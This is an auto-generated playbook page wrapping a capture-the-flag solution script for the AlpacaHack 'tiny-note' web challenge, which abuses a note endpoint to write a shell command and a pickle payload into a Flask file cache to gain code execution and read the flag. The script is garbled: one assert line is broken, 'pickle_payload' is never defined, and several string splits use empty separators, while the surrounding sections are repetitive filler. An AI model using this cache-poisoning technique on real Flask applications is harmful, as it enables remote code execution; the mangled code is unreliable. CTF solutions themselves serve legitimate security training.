# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6CCD02D0CA5AD8AF`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202505_AlpacaHack_Round_11/web/tiny-note/solution/solve.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202505_AlpacaHack_Round_11/web/tiny-note/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L222-L224

## Concept

ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L222-L224

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- web_exploitation
- Flask

## Tools

file

## Phases

### analysis: Review the documented script

ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L222-L224

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import os
import struct
import time
import hashlib
import urllib.parse
import httpx

HOST = os.getenv("HOST", "localhost")
PORT = int(os.getenv("PORT", 3000))

shell_payload = """
bash -c "od /f*>*/*/*"
""".strip()
assert len(shell_payload)  time.time()

client = httpx.Client(base_url=f"http://{HOST}:{PORT}")

res = client.post(
    "/new",
    data={
        "title": "x",
        "content": "test",
    },
)
assert res.status_code == 302
result_path = res.headers["Location"]

res = client.post(
    "/new",
    data={
        "title": "/app/e",
        "content": shell_payload,
    },
)
assert res.status_code == 302

req_path = "/00000000-0000-0000-0000-000000000000/x"

# ref. https://github.com/pallets-eco/flask-caching/blob/v.2.3.0/src/flask_caching/__init__.py#L458-L497
cache_hash = str(hashlib.md5(str(tuple()).encode()).hexdigest())
cache_key = req_path + cache_hash

# ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L210-L216
file_name = hashlib.md5(cache_key.encode()).hexdigest()
print(f"{file_name = }")

res = client.post(
    "/new",
    content=f"title=/tmp/cache/{file_name}&content={urllib.parse.quote(pickle_payload)}",
    headers={
        "Content-Type": "application/x-www-form-urlencoded",
    },
)
assert res.status_code == 302

res = client.get(req_path)
assert res.status_code == 500

res = client.get(result_path)
content = res.text.split("")[1].split("")[0]
print(f"{content = }")

flag = b""
for line in content.splitlines():
    for part in line.strip()[8:].split(" "):
        if not part:
            continue
        flag += int(part, base=8).to_bytes(2, "little")
print(flag.decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202505_AlpacaHack_Round_11/web/tiny-note/solution/solve.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202505_AlpacaHack_Round_11/web/tiny-note/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
